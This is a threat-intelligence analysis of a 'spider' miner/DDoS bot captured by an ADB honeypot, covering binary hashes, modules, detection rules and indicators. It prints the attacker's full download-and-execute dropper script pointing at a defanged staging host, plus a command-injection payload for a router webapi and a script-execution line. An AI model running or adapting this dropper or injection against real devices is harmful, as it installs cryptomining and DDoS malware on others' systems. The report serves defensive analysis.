# 21 — `spider` agent (capture of 2026-12-09)

Static analysis of the `x86_64` binary (size and strings compared against the other 13 builds). No address was contacted.

## 1. Capture

`104.43.15[.]41` connects to the honeypot's ADB port on `2026-12-09` at `09:19:13 UTC` (38-second session, user `root`) and runs the following, line by line in an interactive shell:

```sh
U=hxxp://45.198.224[.]34:48180/spider
A=$(uname -m 2>/dev/null)
case $A in x86_64|amd64)AS=x86_64;; i?86)AS=x86;; armv5*)AS=armv5l;; armv4*)AS=armv4l;;
  armv6*)AS=armv6l;; armv7*)AS=armv7l;; armv8*|aarch64|arm64)AS=aarch64;;
  ppc440*)AS=powerpc-440fp;; ppc*)AS=powerpc;; mips*)AS='mips mipsel';;
  sh4*)AS=sh4;; m68k)AS=m68k;; sparc*)AS=sparc;; arc*)AS=arc;; *)AS=;; esac
[ -n "$AS" ] || exit 1
D=; for X in /usr/bin /usr/sbin /bin /sbin /var/run /dev /var/tmp /tmp; do [ -w $X ] && D=$X && break; done
[ -n "$D" ] || exit 1; B=$D/.s$$; rm -f $B
export SPIDER_NAME=selfrep
for A in $AS; do curl -fsSL -m 90 $U.$A >$B || wget -qO- -T 90 $U.$A >$B || uclient-fetch -qO- $U.$A >$B || continue
  chmod 755 $B; $B >/dev/null 2>&1 && { echo F$((55*55)); rm -f $B; exit 0; }; done
```

(reformatted; the original is on separate lines and repeats the loop with `busybox wget` and `toybox wget`.) The downloaded file is `/spider.<arch>`; for `mips*` it tries `mips` first, then `mipsel`. The program runs in the foreground and, if it exits successfully, the script prints `F3025` (`55*55`) and deletes it: if the program stays running, it must therefore detach from the terminal (deduced from the script, not verified). The script also lists `sparc`: no `sparc` file was captured.

The hidden temporary file is named `.s<PID>` and placed in the first writable directory among `/usr/bin`, `/usr/sbin`, `/bin`, `/sbin`, `/var/run`, `/dev`, `/var/tmp`, `/tmp`. The environment variable `SPIDER_NAME=selfrep` is passed to the program.

The script is in [adb_spider_installer.sh](adb_spider_installer.sh); C source and strings in [decompiled/](decompiled/spider_x86_64_dffaa3b6.c) and [strings/](strings/spider_x86_64_strings.txt).

## 2. The binaries

All are static ELF binaries, stripped of symbols, with the same functionality (strings `Spider-UA`, `kawpow selftest`, `PRI * HTTP/2.0`, `minecraft:brand` in all 14).

| Architecture | Size | SHA-256 |
|---|---|---|
| x86_64 | 771976 | `dffaa3b6fc301eee556a645fedc16e37be496abaaae197ebfd0558956c9b12a6` |
| x86 | 737720 | `e43ec557b678021c6d3b1be53a36b4f1b3ac58fef34f0d2eb57dc66e768e96bf` |
| aarch64 | 818560 | `eff2027356c914bbcbbd052e8c323ec74dd24d776fa147fa7d01ffb62124e691` |
| armv7l | 808196 | `b682f73d6e52ba7a8e00b31b936dbcf2743ac47316e580ceeaae82a1d5be8568` |
| armv6l | 832360 | `d0b993e243a17a4d690b80030d37e100f9ccce7cc99addc9d9adb77c34c49118` |
| armv5l | 812016 | `73b6f74f75d46139b495817805b5440f8b5340a6879644ca70e9f2ccceea9319` |
| armv4l | 815732 | `f67ee84f892e04997148415a2195ba374e539e57ff2173fe4bfb355a62245e21` |
| mips | 1147980 | `aa19f69b169c46ec7288cfa60a02164919986fb193f4d624f42421fc5f13bef0` |
| mipsel | 1151500 | `f5bb5c17ce9d228c3b30619fcdb14aa42a3c31b91b5010e4b66df1e9cd1a483f` |
| powerpc | 815972 | `2c5caaa2429215ebe372d9732220cbd0a3037fc167adf89c8b541903a9b99865` |
| powerpc-440fp | 815972 | `99f2eda79812a4f20f4acaceb24f4b52353fa88aeea464c9d14d7d1c71d7b422` |
| sh4 | 731424 | `0286c20415c10f4d454421938a52566a5b2489517c11b4b00706726a3fd1c026` |
| m68k | 766060 | `20c703ad7985643f7d2614375f422a033aa5d0998fe4f1a3689ebd2c3d3087ef` |
| arc | 658180 | `60b2109a67ea40d9b64d524d2f19491ada41dddabc3e2c2ca697f07996626a8b` |

## 3. Modules (from the `x86_64` binary's strings)

| Module | Evidence |
|---|---|
| **Miner** | `spiderminer/2.0-xmr`, `spiderminer-bench`; self-tests `randomx selftest` and `kawpow selftest`; options `-c <config.json> [-b auto\|cpu\|cuda\|gl] [-t <thread>] [--bench <s>] [--selftest]`; GPU detection (`/proc/driver/nvidia/gpus`, `/sys/class/drm`); `hugepages` |
| **DDoS** | rotating User-Agents (six Chrome/Edge/Android strings) and `Spider-UA`; HTTP/1.1 requests with `Cookie`/`Accept-Language`; HTTP/2 preface `PRI * HTTP/2.0`; TLS (`spider-tls`); UDP with `Via: SIP/2.0/UDP`; game packets (`TSource Engine Query`, `getinfo xxx`, `connect "`, `MC\|Brand`/`minecraft:brand`); parameters `syn,ack,psh`, `spray`, `spoof`, `range`, `proto`, `payload`; for spoofing it reads `/proc/net/arp` and `/proc/net/route` |
| **Propagation** | `POST /cgi-bin/webapi` request with JSON body `{"operation":"set_wifi_client","macaddr":"%s"}` and injection into the `macaddr` field (`1" &&0; BEGIN{system("%s")} #`); execution of a script via `echo '…'>>/tmp/.fsb; sh /tmp/.fsb`. The targeted device was not identified |
| **Persistence** | writes to `/etc/profile.d/<nome>`, `~/.config/systemd/user`, `/etc/systemd/system/`, crontab (`/var/spool/cron/`); working paths `/data/local/tmp`, `/dev/shm`, `/var/tmp` |
| **Process inspection** | `/proc/<pid>/{exe,cmdline,comm,cwd,fd,stat,status,smaps_rollup}` e `/proc/self/oom_score_adj` |
| **Status** | format string `C%d,%d,%ld,%s,%s;` |
| **System information** | `/proc/cpuinfo`, `/proc/meminfo`, `/proc/stat`, `/proc/net/dev`, `/proc/net/tcp`, `boot_id`, hostname, MAC addresses |

## 4. Detection

| Where | What to look for |
|---|---|
| Network (inbound) | ADB sessions running `case $A in x86_64\|amd64)AS=…` and downloading `/spider.<arch>` from a high port |
| Network (outbound) | requests to `hxxp://45.198.224[.]34:48180/spider.<arch>` |
| Host | hidden `.s<PID>` files in `/usr/bin`, `/dev`, `/var/tmp`, `/tmp`; environment variable `SPIDER_NAME` |
| File | rule `Spider_Miner_DDoS_Agent` in [`yara/poseidon_spider_rupy_ldcfg.yar`](../../../../yara/poseidon_spider_rupy_ldcfg.yar) |

## 5. Indicators

| Type | Value | Role |
|---|---|---|
| IPv4 | `104.43.15[.]41` | ADB source |
| IPv4 | `45.198.224[.]34:48180` | staging (`/spider.<arch>`) |
| String | `spiderminer/2.0-xmr`, `Spider-UA`, `SPIDER_NAME=selfrep` | binary and script |

## 6. Limitations

- **No server or pool address is in cleartext in the binary.** The miner requires a configuration file (`-c config.json`) and the rest of the configuration was not found: control server, pool and wallet remain unknown.
- Only the `x86_64` version was examined in detail; the others were compared by size and strings.
- The target of the `/cgi-bin/webapi` module is not identified.
- The function of `SPIDER_NAME=selfrep` is inferred from its name; the reading of the variable was not verified.
